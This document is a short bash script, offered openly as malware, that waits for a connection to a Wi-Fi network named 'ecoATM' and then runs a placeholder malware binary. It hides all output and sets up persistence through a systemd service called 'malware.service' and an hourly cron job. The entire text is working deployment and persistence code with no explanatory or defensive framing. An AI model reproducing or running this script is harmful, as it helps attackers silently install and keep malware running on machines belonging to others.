#!/bin/bash
# Define the target SSID
TARGET_SSID="ecoATM"
# Define the path to your malware
MALWARE_PATH="/path/to/your/malware"
# Function to check if connected to the target SSID
check_connection() {
    current_ssid=$(iwgetid -r)
    if [ "$current_ssid" == "$TARGET_SSID" ]; then
        return 0
    else
        return 1
    fi
}
# Wait for connection to the target SSID
while ! check_connection; do
    sleep 5
done
# Deploy malware
echo "Connected to $TARGET_SSID. Deploying malware..." > /dev/null 2>&1
chmod +x $MALWARE_PATH > /dev/null 2>&1
$MALWARE_PATH > /dev/null 2>&1
# Add to startup scripts for persistence using systemd
STARTUP_SCRIPT_PATH="/etc/systemd/system/malware.service"
cat <<EOF | sudo tee $STARTUP_SCRIPT_PATH > /dev/null
[Unit]
Description=Malware Persistence Service
[Service]
ExecStart=$MALWARE_PATH
Restart=always
[Install]
WantedBy=multi-user.target
EOF
sudo systemctl enable malware.service > /dev/null 2>&1
sudo systemctl start malware.service > /dev/null 2>&1
# Add to cron for additional persistence
(crontab -l 2>/dev/null; echo "0 * * * * $MALWARE_PATH > /dev/null 2>&1") | crontab -
echo "Malware deployed and set to run at startup and periodically." > /dev/null 2>&1
